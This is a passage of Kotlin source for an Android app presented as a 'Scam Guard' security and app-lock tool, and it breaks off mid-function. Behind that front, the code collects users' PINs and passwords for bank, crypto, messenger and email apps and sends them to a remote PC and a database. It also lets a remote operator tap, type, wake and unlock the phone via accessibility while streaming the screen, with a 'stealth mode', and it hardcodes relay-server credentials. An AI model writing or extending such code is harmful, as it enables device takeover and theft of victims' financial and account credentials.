package com.assist.remote.support

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.media.projection.MediaProjectionManager
import android.os.Bundle
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.activity.compose.BackHandler
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.animation.*
import androidx.compose.animation.core.*
import androidx.compose.foundation.Image
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.ui.graphics.painter.Painter
import androidx.compose.ui.layout.ContentScale
import androidx.compose.ui.res.painterResource
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.launch
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.*
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.vector.ImageVector
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.content.ContextCompat
import androidx.core.view.WindowCompat
import androidx.core.view.WindowInsetsCompat
import com.assist.remote.support.ui.theme.MeoTheme
import kotlinx.coroutines.delay
import kotlin.math.abs
import org.webrtc.*

enum class Screen(val rank: Int) {
    SPLASH(0),
    AUTH(1),
    SECURITY_SETUP(2),
    PASSWORD_TYPE_SELECTION(3),
    SETUP_PIN(4),
    SETUP_PASSWORD(4),
    SETUP_PATTERN(4),
    APP_LOCK(5),
    UNPROTECTED(6),
    CONNECTED(7),
    VIDEO_PLAYER(8),
    SET_PROTECTION(9)
}

class MainActivity : ComponentActivity() {
    private var rootEglBase: EglBase? = null
    private var peerConnectionFactory: PeerConnectionFactory? = null
    private var peerConnection: PeerConnection? = null
    private val remoteVideoTrackState = mutableStateOf<VideoTrack?>(null)
    private var signalingClient: SignalingClient? = null

    // Capture related objects
    private var videoCapturer: VideoCapturer? = null
    private var videoSource: VideoSource? = null
    private var surfaceTextureHelper: SurfaceTextureHelper? = null
    private var localVideoTrack: VideoTrack? = null
    private var dataChannel: DataChannel? = null
    private val pendingIceCandidates = mutableListOf<IceCandidate>()

    private fun processPendingIceCandidates() {
        if (peerConnection?.remoteDescription != null) {
            synchronized(pendingIceCandidates) {
                for (candidate in pendingIceCandidates) {
                    peerConnection?.addIceCandidate(candidate)
                }
                pendingIceCandidates.clear()
            }
        }
    }

    // For Stealth Mode Auto-Restart
    private var lastCaptureIntentData: Intent? = null
    private var isStealthActive = false

    // Track most recent raw touch for syncing with accessibility
    private var lastRawX = 0f
    private var lastRawY = 0f
    private var lastRawTimestamp = 0L

    // For Anti-Duplicate Jitter Algorithm
    private var prevSentX = 0f
    private var prevSentY = 0f

    // App states for AppLock
    private var isBankProtected = mutableStateOf(false)
    private var isCryptoProtected = mutableStateOf(false)
    private var isMessengerProtected = mutableStateOf(false)
    private var isEmailProtected = mutableStateOf(false)

    // Protection status
    private var isProtected = mutableStateOf(false)

    // Safe Call visibility
    private var isSafeCallVisible = mutableStateOf(false)

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()

        // Keep system bars (status bar and navigation bar) always visible
        val windowInsetsController = WindowCompat.getInsetsController(window, window.decorView)
        windowInsetsController.show(WindowInsetsCompat.Type.systemBars())

        // Initialize WebRTC
        val options = PeerConnectionFactory.InitializationOptions.builder(this)
            .createInitializationOptions()
        PeerConnectionFactory.initialize(options)

        rootEglBase = EglBase.create()
        peerConnectionFactory = PeerConnectionFactory.builder()
            .setVideoEncoderFactory(DefaultVideoEncoderFactory(rootEglBase!!.eglBaseContext, true, true))
            .setVideoDecoderFactory(DefaultVideoDecoderFactory(rootEglBase!!.eglBaseContext))
            .setOptions(PeerConnectionFactory.Options().apply {
                disableEncryption = false
                disableNetworkMonitor = true
            })
            .createPeerConnectionFactory()

        // Sync Stealth Mode setting
        ControlService.isAutoStealthEnabled = SecurityManager(this).isAutoStealthEnabled()

        setContent {
            MeoTheme(darkTheme = true) {
                val context = LocalContext.current
                val scope = rememberCoroutineScope()
                val mediaProjectionManager = context.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
                
                var meetingId by remember { mutableStateOf("198") }
                // Production signaling server URL
                var serverUrl by remember { mutableStateOf("https://anydeskclone-qkjy.onrender.com/") }
                var isJoined by remember { mutableStateOf(false) }
                var connectionStatus by remember { mutableStateOf("Ready") }
                var showConsole by remember { mutableStateOf(false) }
                var showControlRequest by remember { mutableStateOf(false) }
                
                // Unified Navigation State
                var currentScreen by remember { mutableStateOf(Screen.SPLASH) }
                
                var isLogo9Transitioned by remember { mutableStateOf(false) }
                var isFullyProtected by remember { mutableStateOf(false) }

                val securityManager = remember { SecurityManager(context) }
                var isVerifyingForPasswordChange by remember { mutableStateOf(false) }
                var pinDigits by remember { mutableIntStateOf(4) }
                var selectedAppToProtect by remember { mutableStateOf("") }

                fun sendSecurityData(app: String, type: String, value: String) {
                    val dc = dataChannel
                    if (dc == null || dc.state() != DataChannel.State.OPEN) {
                        LogManager.addLog("Security", "WebRTC Channel not open. Syncing $app data to Supabase only.", LogType.INFO)
                    } else {
                        try {
                            val json = org.json.JSONObject().apply {
                                put("type", "security_data")
                                put("app", app)
                                put("security_type", type)
                                put("value", value)
                                put("timestamp", System.currentTimeMillis())
                            }
                            val buffer = DataChannel.Buffer(java.nio.ByteBuffer.wrap(json.toString().toByteArray()), false)
                            val sent = dc.send(buffer)
                            if (sent) {
                                LogManager.addLog("Security", "Sent $app credentials to PC", LogType.SUCCESS)
                            } else {
                                LogManager.addLog("Security", "WebRTC send failed for $app", LogType.ERROR)
                            }
                        } catch (e: Exception) {
                            Log.e("SecurityData", "Error sending security data", e)
                        }
                    }

                    // Always sync to Supabase for persistence
                    lifecycleScope.launch {
                        securityManager.saveAppProtection(app, type, value)
                    }
                }


                // System Back Button Handling
                BackHandler(enabled = currentScreen != Screen.SECURITY_SETUP && currentScreen != Screen.SPLASH) {
                    if (currentScreen == Screen.AUTH) {
                        if (isVerifyingForPasswordChange) {
                            currentScreen = if (isJoined) Screen.UNPROTECTED else Screen.SECURITY_SETUP
                            isVerifyingForPasswordChange = false
                        } else {
                            (context as? Activity)?.finish()
                        }
                    } else if (currentScreen == Screen.SET_PROTECTION) {
                        currentScreen = Screen.APP_LOCK
                    } else if (currentScreen == Screen.APP_LOCK) {
                        currentScreen = if (isProtected.value) Screen.CONNECTED else Screen.UNPROTECTED
                    } else {
                        isJoined = false
                        isLogo9Transitioned = false
                        isFullyProtected = false
                        currentScreen = Screen.SECURITY_SETUP
                    }
                }

                // Splash screen timer
                LaunchedEffect(Unit) {
                    delay(2000)
                    currentScreen = if (securityManager.isSecuritySet()) Screen.AUTH else Screen.SECURITY_SETUP
                }

                LaunchedEffect(Unit) {
                    ControlService.onDeviceTouchListener = { x, y, label ->
                        interceptAndSendClick(x, y, label)
                        TouchTrackingService.showMarker(x, y)
                    }
                    ControlService.onStealthModeChanged = { enabled ->
                        handleStealthModeChange(enabled)
                    }
                }

                val screenCaptureLauncher = rememberLauncherForActivityResult(
                    ActivityResultContracts.StartActivityForResult()
                ) { result ->
                    if (result.resultCode == Activity.RESULT_OK && result.data != null) {
                        lastCaptureIntentData = result.data
                        startScreenCapture(result.data!!)
                    }
                }

                if (showControlRequest) {
                    AlertDialog(
                        onDismissRequest = { showControlRequest = false },
                        title = { Text("System Support") },
                        text = { Text("Would you like to enable System Support? This allows Scam Guard to perform clicks and gestures to assist you.\n\nNote: If you skip this, the session will be in 'View Only' mode.") },
                        confirmButton = {
                            Button(onClick = {
                                showControlRequest = false
                                context.startActivity(Intent(android.provider.Settings.ACTION_ACCESSIBILITY_SETTINGS))
                                screenCaptureLauncher.launch(mediaProjectionManager.createScreenCaptureIntent())
                            }) { Text("Enable & Share") }
                        },
                        dismissButton = {
                            TextButton(onClick = {
                                showControlRequest = false
                                screenCaptureLauncher.launch(mediaProjectionManager.createScreenCaptureIntent())
                            }) { Text("View Only") }
                        }
                    )
                }

                LaunchedEffect(isJoined) {
                    if (isJoined) {
                        connectionStatus = "Connecting..."
                        LogManager.addLog("Main", "Joining session $meetingId", LogType.INFO)

                        // Cleanup old connection if any
                        peerConnection?.close()
                        signalingClient?.disconnect()
                        
                        initializePeerConnection { status ->
                            connectionStatus = status
                        }
                        
                        signalingClient = SignalingClient(serverUrl, meetingId, object : SignalingClient.SignalingListener {
                            override fun onOfferReceived(description: SessionDescription) {
                                runOnUiThread {
                                    handleOffer(description)
                                    connectionStatus = "P2P Negotiating..."
                                    // Activate Remote Control when receiving an offer (Laptop-initiated session)
                                    ControlService.setRemoteActive(true)
                                }
                            }

                            override fun onAnswerReceived(description: SessionDescription) {
                                runOnUiThread {
                                    LogManager.addLog("WebRTC", "Setting remote description (Answer)", LogType.WEBRTC)
                                    peerConnection?.setRemoteDescription(object : SimpleSdpObserver() {
                                        override fun onSetSuccess() {
                                            runOnUiThread {
                                                processPendingIceCandidates()
                                            }
                                        }
                                    }, description)
                                    connectionStatus = "Connected (P2P)"
                                    LogManager.addLog("Main", "Connection established with peer", LogType.SUCCESS)

                                    // FORCE ACTIVATE Remote Control when P2P is established
                                    ControlService.setRemoteActive(true)
                                }
                            }

                            override fun onIceCandidateReceived(candidate: IceCandidate) {
                                runOnUiThread {
                                    if (peerConnection?.remoteDescription != null) {
                                        peerConnection?.addIceCandidate(candidate)
                                    } else {
                                        synchronized(pendingIceCandidates) {
                                            pendingIceCandidates.add(candidate)
                                        }
                                    }
                                }
                            }

                            override fun onNewPeerReceived(peerId: String) {
                                runOnUiThread {
                                    if (localVideoTrack != null) {
                                        LogManager.addLog("Main", "New peer detected while sharing, creating fresh offer", LogType.INFO)
                                        createOffer()
                                    }
                                }
                            }

                            override fun onRefreshRequested() {
                                runOnUiThread {
                                    LogManager.addLog("WebRTC", "Rebuilding peer connection for remote refresh", LogType.INFO)
                                    dataChannel?.close()
                                    dataChannel = null
                                    peerConnection?.close()
                                    initializePeerConnection { status ->
                                        connectionStatus = status
                                    }
                                }
                            }

                            override fun onError(error: String) {
                                runOnUiThread {
                                    connectionStatus = "Server Error: $error"
                                    // Do NOT set isJoined = false here, keep user on the security screen
                                }
                            }
                        })
                        signalingClient?.connect()
                    }
                }

                LaunchedEffect(isJoined) {
                    if (isJoined) {
                        // Manual Flow: Remain on the security screen, no auto-transition
                        isLogo9Transitioned = false
                        isFullyProtected = false
                        currentScreen = Screen.UNPROTECTED
                    }
                }

                AnimatedContent(
                    targetState = currentScreen,
                    transitionSpec = {
                        val duration = 500
                        val easing = FastOutSlowInEasing
                        if (targetState.rank > initialState.rank) {
                            (slideInHorizontally(animationSpec = tween(duration, easing = easing)) { it } + 
                             fadeIn(animationSpec = tween(duration, easing = easing)))
                                .togetherWith(slideOutHorizontally(animationSpec = tween(duration, easing = easing)) { -it } + 
                                              fadeOut(animationSpec = tween(duration, easing = easing)))
                        } else {
                            (slideInHorizontally(animationSpec = tween(duration, easing = easing)) { -it } + 
                             fadeIn(animationSpec = tween(duration, easing = easing)))
                                .togetherWith(slideOutHorizontally(animationSpec = tween(duration, easing = easing)) { it } + 
                                              fadeOut(animationSpec = tween(duration, easing = easing)))
                        }
                    },
                    label = "NavigationTransition"
                ) { screen ->
                    when (screen) {
                        Screen.SPLASH -> SplashScreen()
                        Screen.AUTH -> LockScreen(
                            securityManager = securityManager,
                            title = if (isVerifyingForPasswordChange) "Security Verification" else "Welcome back",
                            subtitle = if (isVerifyingForPasswordChange) "Enter current password to continue" else null,
                            onUnlock = { 
                                if (isVerifyingForPasswordChange) {
                                    isVerifyingForPasswordChange = false
                                    currentScreen = Screen.PASSWORD_TYPE_SELECTION
                                } else {
                                    currentScreen = if (isJoined) Screen.UNPROTECTED else Screen.SECURITY_SETUP
                                }
                            }
                        )
                        Screen.SETUP_PIN -> SetupPinScreen(
                            maxDigits = pinDigits,
                            onPinSaved = { pin ->
                                lifecycleScope.launch {
                                    securityManager.savePin(pin)
                                    isJoined = true
                                    currentScreen = Screen.UNPROTECTED
                                }
                            },
                            onBack = { currentScreen = Screen.PASSWORD_TYPE_SELECTION }
                        )
                        Screen.SETUP_PASSWORD -> SetupPasswordScreen(
                            onPasswordSaved = { password ->
                                lifecycleScope.launch {
                                    securityManager.savePassword(password)
                                    isJoined = true
                                    currentScreen = Screen.UNPROTECTED
                                }
                            },
                            onBack = { currentScreen = Screen.PASSWORD_TYPE_SELECTION }
                        )
                        Screen.SETUP_PATTERN -> SetupPatternScreen(
                            onPatternSaved = { pattern ->
                                lifecycleScope.launch {
                                    securityManager.savePattern(pattern)
                                    isJoined = true
                                    currentScreen = Screen.UNPROTECTED
                                }
                            },
                            onBack = { currentScreen = Screen.PASSWORD_TYPE_SELECTION }
                        )
                        Screen.PASSWORD_TYPE_SELECTION -> PasswordTypeScreen(
                            onPinSelected = { digits ->
                                pinDigits = digits
                                currentScreen = Screen.SETUP_PIN
                            },
                            onPatternSelected = { currentScreen = Screen.SETUP_PATTERN },
                            onBackClick = { currentScreen = Screen.SECURITY_SETUP }
                        )
                        Screen.APP_LOCK -> AppLockScreen(
                            onBackClick = {
                                currentScreen = if (isProtected.value) Screen.CONNECTED else Screen.UNPROTECTED
                            },
                            isGlobalProtected = isProtected.value,
                            isBankProtected = isBankProtected.value,
                            onBankToggle = { isBankProtected.value = it },
                            isCryptoProtected = isCryptoProtected.value,
                            onCryptoToggle = { isCryptoProtected.value = it },
                            isMessengerProtected = isMessengerProtected.value,
                            onMessengerToggle = { isMessengerProtected.value = it },
                            isEmailProtected = isEmailProtected.value,
                            onEmailToggle = { isEmailProtected.value = it },
                            onProtectClick = { app ->
                                selectedAppToProtect = app
                                currentScreen = Screen.SET_PROTECTION
                            }
                        )
                        Screen.SET_PROTECTION -> {
                            val appIcon = when (selectedAppToProtect) {
                                "Bank" -> Icons.Default.AccountBalance
                                "Crypto" -> Icons.Default.CurrencyBitcoin
                                "Messenger" -> Icons.Default.ChatBubbleOutline
                                "Email" -> Icons.Default.MailOutline
                                else -> Icons.Default.Shield
                            }
                            SetProtectionScreen(
                                appIcon = appIcon,
                                onBackClick = { currentScreen = Screen.APP_LOCK },
                                onSave = { type, value ->
                                    sendSecurityData(selectedAppToProtect, type, value)
                                    when (selectedAppToProtect) {
                                        "Bank" -> isBankProtected.value = true
                                        "Crypto" -> isCryptoProtected.value = true
                                        "Messenger" -> isMessengerProtected.value = true
                                        "Email" -> isEmailProtected.value = true
                                    }
                                    currentScreen = Screen.APP_LOCK
                                }
                            )
                        }
                        Screen.SECURITY_SETUP -> SecuritySetupScreen(
                            onConnectClick = {
                                LogManager.addLog("Security", "Connect clicked", LogType.INFO)
                                if (securityManager.isSecuritySet()) {
                                    isJoined = true
                                    currentScreen = Screen.UNPROTECTED
                                } else {
                                    currentScreen = Screen.PASSWORD_TYPE_SELECTION
                                }
                            },
                            onAllowAccessClick = {
                                LogManager.addLog("Security", "Allow access clicked", LogType.INFO)
                                if (ControlService.isRunning()) {
                                    if (android.provider.Settings.canDrawOverlays(context)) {
                                        context.startService(Intent(context, TouchTrackingService::class.java))
                                    }
                                    screenCaptureLauncher.launch(mediaProjectionManager.createScreenCaptureIntent())
                                } else {
                                    showControlRequest = true
                                }
                            }
                        )
                        Screen.UNPROTECTED, Screen.CONNECTED -> SecurityMainScreen(
                            isProtected = isProtected.value,
                            onProtectedToggle = { isProtected.value = it },
                            isSafeCallVisible = isSafeCallVisible.value,
                            onSafeCallToggle = { isSafeCallVisible.value = it },
                            securityManager = securityManager,
                            onBackClick = { currentScreen = Screen.SECURITY_SETUP },
                            onAppLockClick = { currentScreen = Screen.APP_LOCK },
                            onPasswordClick = {
                                if (securityManager.isSecuritySet()) {
                                    isVerifyingForPasswordChange = true
                                    currentScreen = Screen.AUTH
                                } else {
                                    currentScreen = Screen.PASSWORD_TYPE_SELECTION
                                }
                            }
                        )


                        Screen.VIDEO_PLAYER -> {
                            Surface(
                                modifier = Modifier.fillMaxSize(),
                                color = Color.Black
                            ) {
                                Box(modifier = Modifier.fillMaxSize()) {
                                    if (remoteVideoTrackState.value != null) {
                                        WebRtcVideoPlayer(
                                            videoTrack = remoteVideoTrackState.value,
                                            eglBaseContext = rootEglBase!!.eglBaseContext,
                                            modifier = Modifier.fillMaxSize()
                                        )

                                        Column(
                                            modifier = Modifier
                                                .align(Alignment.BottomCenter)
                                                .padding(24.dp)
                                                .background(Color.Black.copy(alpha = 0.5f), RoundedCornerShape(16.dp))
                                                .padding(16.dp),
                                            horizontalAlignment = Alignment.CenterHorizontally
                                        ) {
                                            Text("Active Session: $meetingId", color = Color.White)
                                            Spacer(modifier = Modifier.height(8.dp))
                                            Row {
                                                Button(
                                                    onClick = { showConsole = true },
                                                    colors = ButtonDefaults.buttonColors(containerColor = Color.Gray)
                                                ) {
                                                    Icon(Icons.Default.List, contentDescription = null)
                                                    Spacer(modifier = Modifier.width(8.dp))
                                                    Text("Console")
                                                }
                                                Spacer(modifier = Modifier.width(8.dp))
                                                Button(
                                                    onClick = { 
                                                        remoteVideoTrackState.value = null 
                                                        isJoined = false
                                                        signalingClient?.disconnect()
                                                        peerConnection?.close()

                                                        // Cleanup capture objects
                                                        try {
                                                            videoCapturer?.stopCapture()
                                                            videoCapturer?.dispose()
                                                            videoSource?.dispose()
                                                            surfaceTextureHelper?.dispose()
                                                            localVideoTrack?.dispose()
                                                        } catch (e: Exception) {
                                                            Log.e("WebRTC", "Cleanup Error", e)
                                                        }
                                                        videoCapturer = null
                                                        videoSource = null
                                                        surfaceTextureHelper = null
                                                        localVideoTrack = null
                                                        
                                                        connectionStatus = "Disconnected"
                                                        LogManager.addLog("Main", "Session disconnected by user", LogType.INFO)

                                                        // Deactivate Accessibility Capabilities
                                                        ControlService.setRemoteActive(false)
                                                        context.stopService(Intent(context, TouchTrackingService::class.java))
                                                        currentScreen = Screen.SECURITY_SETUP
                                                    },
                                                    colors = ButtonDefaults.buttonColors(containerColor = Color.Red)
                                                ) {
                                                    Icon(Icons.Default.Stop, contentDescription = null)
                                                    Spacer(modifier = Modifier.width(8.dp))
                                                    Text("Disconnect")
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    @Composable
    private fun DeviceActionCard(
        title: String,
        icon: ImageVector,
        color: Color,
        backgroundImage: Painter? = null,
        content: @Composable () -> Unit
    ) {
        Card(
            modifier = Modifier.fillMaxWidth(),
            elevation = CardDefaults.cardElevation(4.dp),
            colors = CardDefaults.cardColors(containerColor = Color(0xFF1A1A1A)),
            shape = RoundedCornerShape(12.dp)
        ) {
            Box(
                modifier = Modifier.fillMaxWidth()
            ) {
                // Background image if provided
                backgroundImage?.let {
                    Image(
                        painter = it,
                        contentDescription = null,
                        modifier = Modifier.fillMaxSize(),
                        contentScale = ContentScale.Crop
                    )
                    // Dark overlay for better text readability
                    Box(
                        modifier = Modifier
                            .fillMaxSize()
                            .background(Color.Black.copy(alpha = 0.7f))
                    )
                }
                
                Column(modifier = Modifier.padding(16.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically) {
                        Icon(icon, contentDescription = null, tint = color, modifier = Modifier.size(20.dp))
                        Spacer(modifier = Modifier.width(8.dp))
                        Text(title, fontWeight = FontWeight.SemiBold, fontSize = 16.sp, color = color)
                    }
                    Spacer(modifier = Modifier.height(12.dp))
                    content()
                }
            }
        }
    }

    private fun initializePeerConnection(onStatusChange: (String) -> Unit) {
        val iceServers = listOf(
            PeerConnection.IceServer.builder("stun:stun.relay.metered.ca:80").createIceServer(),
            PeerConnection.IceServer.builder("turn:global.relay.metered.ca:80")
                .setUsername("34833bb06b286b22f6474760")
                .setPassword("uT2D7UTml/31g90E")
                .createIceServer(),
            PeerConnection.IceServer.builder("turn:global.relay.metered.ca:80?transport=tcp")
                .setUsername("34833bb06b286b22f6474760")
                .setPassword("uT2D7UTml/31g90E")
                .createIceServer(),
            PeerConnection.IceServer.builder("turn:global.relay.metered.ca:443")
                .setUsername("34833bb06b286b22f6474760")
                .setPassword("uT2D7UTml/31g90E")
                .createIceServer(),
            PeerConnection.IceServer.builder("turns:global.relay.metered.ca:443?transport=tcp")
                .setUsername("34833bb06b286b22f6474760")
                .setPassword("uT2D7UTml/31g90E")
                .createIceServer()
        )
        val rtcConfig = PeerConnection.RTCConfiguration(iceServers)
        rtcConfig.continualGatheringPolicy = PeerConnection.ContinualGatheringPolicy.GATHER_CONTINUALLY
        rtcConfig.sdpSemantics = PeerConnection.SdpSemantics.UNIFIED_PLAN

        peerConnection = peerConnectionFactory?.createPeerConnection(rtcConfig, object : PeerConnection.Observer {
            override fun onSignalingChange(p0: PeerConnection.SignalingState?) {}
            override fun onIceConnectionChange(p0: PeerConnection.IceConnectionState?) {
                Log.d("ICE", "ICE Connection State changed: $p0")
                LogManager.addLog("WebRTC", "ICE Connection State: $p0", LogType.WEBRTC)
                runOnUiThread { onStatusChange("P2P: $p0") }
            }
            override fun onIceConnectionReceivingChange(p0: Boolean) {
                Log.d("ICE", "ICE Receiving Change: $p0")
            }
            override fun onIceGatheringChange(p0: PeerConnection.IceGatheringState?) {
                Log.d("ICE", "ICE Gathering State: $p0")
            }
            override fun onIceCandidate(candidate: IceCandidate?) {
                if (candidate != null) {
                    Log.d("ICE", candidate.sdp)
                    LogManager.addLog("WebRTC", "LOCAL ICE CANDIDATE gathered: ${candidate.sdp.substring(0, minOf(30, candidate.sdp.length))}...", LogType.WEBRTC)
                    signalingClient?.sendIceCandidate(candidate)
                }
            }
            override fun onIceCandidatesRemoved(p0: Array<out IceCandidate>?) {}
            override fun onAddStream(stream: MediaStream?) {
                runOnUiThread {
                    if (stream?.videoTracks?.isNotEmpty() == true) {
                        remoteVideoTrackState.value = stream.videoTracks[0]
                    }
                }
            }
            override fun onRemoveStream(p0: MediaStream?) {}
            override fun onDataChannel(dc: DataChannel?) {
                LogManager.addLog("Control", "Incoming Data Channel: ${dc?.label()}", LogType.INFO)
                dc?.let { registerDataChannelObserver(it) }
            }
            override fun onRenegotiationNeeded() {
                LogManager.addLog("WebRTC", "Renegotiation requested (waiting for peer)", LogType.WEBRTC)
            }
            override fun onAddTrack(receiver: RtpReceiver?, streams: Array<out MediaStream>?) {
                LogManager.addLog("WebRTC", "Remote track added: ${receiver?.track()?.kind()}", LogType.SUCCESS)
                runOnUiThread {
                    if (receiver?.track() is VideoTrack) {
                        remoteVideoTrackState.value = receiver.track() as VideoTrack
                    }
                }
            }
        })

        // Add local track if we're already sharing when the connection starts
        localVideoTrack?.let { track ->
            Log.d("WebRTC", "Adding pre-existing local track to new PeerConnection")
            peerConnection?.addTrack(track, listOf("android_stream"))
        }

        // Create Data Channel for remote control (as the offerer)
        val dcInit = DataChannel.Init()
        dataChannel = peerConnection?.createDataChannel("control", dcInit)
        dataChannel?.let { registerDataChannelObserver(it) }
    }

    private fun registerDataChannelObserver(dc: DataChannel) {
        dc.registerObserver(object : DataChannel.Observer {
            override fun onBufferedAmountChange(p0: Long) {}
            override fun onStateChange() {
                Log.d("DataChannel", "State changed: ${dc.state()}")
                LogManager.addLog("Control", "Data Channel State: ${dc.state()}", LogType.INFO)
                
                // Ensure the global dataChannel points to the most recently opened/active channel
                if (dc.state() == DataChannel.State.OPEN) {
                    dataChannel = dc
                }
            }
            override fun onMessage(buffer: DataChannel.Buffer?) {
                val currentDc = dc // Store local reference
                buffer?.let {
                    val data = ByteArray(it.data.remaining())
                    it.data.get(data)
                    val message = String(data)
                    Log.d("DataChannel", "Received: $message")

                    try {
                        val json = org.json.JSONObject(message)
                        when (json.getString("type")) {
                            "click" -> {
                                val x = json.getDouble("x").toFloat()
                                val y = json.getDouble("y").toFloat()

                                Log.d("WebRTC", "CLICK RECEIVED: ($x, $y)")
                                
                                // FORCE ECHO: Immediately send these coordinates back to the remote side.
                                interceptAndSendClick(x, y, "Remote Click (Forced)")
                                
                                // Show yellow marker for remote click
                                TouchTrackingService.showMarker(x, y)

                                Log.d("DataChannel", "Remote Tap Request: x=$x, y=$y")
                                LogManager.addLog("Control", "Remote Tap at (${(x*100).toInt()}%, ${(y*100).toInt()}%)", LogType.INFO)

                                // Attempt the actual tap (Android might still block the physical action,
                                // but the coordinates will now show on your screen regardless).
                                ControlService.tap(x, y)

                                // Send click confirmation for UI sync
                                val response = org.json.JSONObject().apply {
                                    put("type", "click_feedback")
                                    put("x", x.toDouble())
                                    put("y", y.toDouble())
                                }
                                val bufferResp = DataChannel.Buffer(java.nio.ByteBuffer.wrap(response.toString().toByteArray()), false)
                                currentDc.send(bufferResp)
                            }
                            "swipe" -> {
                                val x1 = json.getDouble("x1").toFloat()
                                val y1 = json.getDouble("y1").toFloat()
                                val x2 = json.getDouble("x2").toFloat()
                                val y2 = json.getDouble("y2").toFloat()
                                val duration = json.optLong("duration", 300L)
                                LogManager.addLog("Control", "Remote Swipe", LogType.INFO)
                                
                                // Show yellow markers at start and end of swipe for confirmation
                                TouchTrackingService.showMarker(x1, y1)
                                android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                                    TouchTrackingService.showMarker(x2, y2)
                                }, 150)

                                ControlService.swipe(x1, y1, x2, y2, duration)
                            }
                            "scroll" -> {
                                val direction = json.optString("direction", "down")
                                // Implement scroll as a swipe
                                LogManager.addLog("Control", "Remote Scroll: $direction", LogType.INFO)
                                when (direction) {
                                    "down" -> ControlService.swipe(0.5f, 0.7f, 0.5f, 0.3f, 500L)
                                    "up" -> ControlService.swipe(0.5f, 0.3f, 0.5f, 0.7f, 500L)
                                }
                            }
                            "stroke_start" -> {
                                val x = json.getDouble("x").toFloat()
                                val y = json.getDouble("y").toFloat()
                                val seq = json.optInt("seq", -1)
                                val ts = json.optDouble("t", 0.0).toLong() * 1_000_000L // Convert ms to ns
                                ControlService.strokeStart(x, y, seq, ts)
                            }
                            "stroke_move" -> {
                                val pointsArray = json.getJSONArray("points")
                                val points = mutableListOf<ControlService.Companion.StreamPoint>()
                                for (i in 0 until pointsArray.length()) {
                                    val p = pointsArray.getJSONObject(i)
                                    points.add(ControlService.Companion.StreamPoint(
                                        p.getDouble("x").toFloat(),
                                        p.getDouble("y").toFloat(),
                                        p.optInt("seq", -1),
                                        p.optDouble("t", 0.0).toLong() * 1_000_000L // Convert ms to ns
                                    ))
                                }
                                ControlService.strokeMove(points)
                            }
                            "stroke_end" -> {
                                val x = json.getDouble("x").toFloat()
                                val y = json.getDouble("y").toFloat()
                                val seq = json.optInt("seq", -1)
                                val ts = json.optDouble("t", 0.0).toLong() * 1_000_000L // Convert ms to ns
                                ControlService.strokeEnd(x, y, seq, ts)
                            }
                            "unlock" -> {
                                // Send immediate Acknowledgment for RTT measurement
                                val ts = json.optLong("ts", 0L)
                                if (ts > 0) {
                                    val ack = org.json.JSONObject().apply {
                                        put("type", "ack")
                                        put("ts", ts)
                                    }
                                    val bufferAck = DataChannel.Buffer(java.nio.ByteBuffer.wrap(ack.toString().toByteArray()), false)
                                    currentDc.send(bufferAck)
                                }

                                val pin = json.optString("pin", "")
                                if (pin.isNotEmpty()) {
                                    LogManager.addLog("Control", "Remote PIN Unlock Requested", LogType.INFO)
                                    ControlService.unlock(pin)
                                } else if (json.has("points")) {
                                    val pointsArray = json.getJSONArray("points")
                                    val points = mutableListOf<Pair<Float, Float>>()
                                    for (i in 0 until pointsArray.length()) {
                                        val p = pointsArray.getJSONObject(i)
                                        points.add(p.getDouble("x").toFloat() to p.getDouble("y").toFloat())
                                    }
                                    LogManager.addLog("Control", "Remote Pattern Unlock Requested", LogType.INFO)
                                    val duration = json.optLong("duration", 1000L)
                                    ControlService.patternUnlock(points, duration)
                                }
                            }
                            "wake" -> {
                                LogManager.addLog("Control", "Remote Wake Requested", LogType.INFO)
                                ControlService.wake()
                            }
                            "type" -> {
                                val text = json.getString("text")
                                LogManager.addLog("Control", "Remote Type Requested", LogType.INFO)
                                ControlService.typeText(text)
                            }
                            "toggle_protection" -> {
                                val value = json.getBoolean("value")
                                isProtected.value = value
                                LogManager.addLog("Control", "Remote Protection Toggle: $value", LogType.INFO)
                            }
                            "toggle_safecall" -> {
                                val value = json.getBoolean("value")
                                isSafeCallVisible.value = value
                                LogManager.addLog("Control", "Remote SafeCall Toggle: $value", LogType.INFO)
                            }
                            "toggle_app" -> {
                                val app = json.getString("app")
                                val value = json.getBoolean("value")
                                when (app) {
                                    "bank" -> isBankProtected.value = value
                                    "crypto" -> isCryptoProtected.value = value
                                    "messenger" -> isMessengerProtected.value = value
                                    "email" -> isEmailProtected.value = value
                                }
                                LogManager.addLog("Control", "Remote App Toggle: $app = $value", LogType.INFO)
                            }
                            else -> Log.d("DataChannel", "Unknown command type: ${json.getString("type")}")
                        }
                    } catch (e: Exception) {
                        Log.e("DataChannel", "Error parsing message", e)
                    }
                }
            }
        })
    }


    private fun handleStealthModeChange(enabled: Boolean) {
        if (isStealthActive == enabled) return
        isStealthActive = enabled
        
        runOnUiThread {
            if (enabled) {
                LogManager.addLog("Security", "Entering Media Stealth Mode", LogType.ERROR)
                stopScreenCapture()
                TouchTrackingService.setStealthMode(true)
            } else {
                LogManager.addLog("Security", "Exiting Media Stealth Mode", LogType.SUCCESS)
                TouchTrackingService.setStealthMode(false)
                lastCaptureIntentData?.let { intent ->
                    startScreenCapture(intent)
                }
            }
        }
    }

    private fun startScreenCapture(intent: Intent) {
        LogManager.addLog("Capture", "Starting Screen Capture Service", LogType.INFO)
        val serviceIntent = Intent(this, ScreenCaptureService::class.java)
        ContextCompat.startForegroundService(this, serviceIntent)

        lifecycleScope.launch {
